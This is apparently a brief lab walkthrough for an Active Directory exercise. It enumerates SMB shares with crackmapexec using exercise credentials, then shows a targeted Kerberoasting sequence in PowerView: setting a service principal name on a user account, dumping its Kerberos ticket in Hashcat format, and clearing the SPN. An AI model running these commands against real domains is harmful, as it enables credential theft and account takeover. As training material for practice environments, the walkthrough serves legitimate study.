# Walkthrough: Shares and Service Accounts

## Question 1

List the shares with the credentials of the exercise and open the script in `HarvestPlans`:

```bash
crackmapexec smb 192.168.56.20 -u basil.thyme -p 'Marmalade!23' --shares
```

## Question 2

From a Windows machine joined to the domain, PowerView does the same in three steps:

```powershell
Import-Module .\PowerView.ps1
Set-DomainObject -Identity clementine.oak -Set @{serviceprincipalname='http/orchard'}
Get-DomainSPNTicket -SPN 'http/orchard' -OutputFormat Hashcat
Set-DomainObject -Identity clementine.oak -Clear serviceprincipalname
```

Clearing is fine here because the account had no SPN.
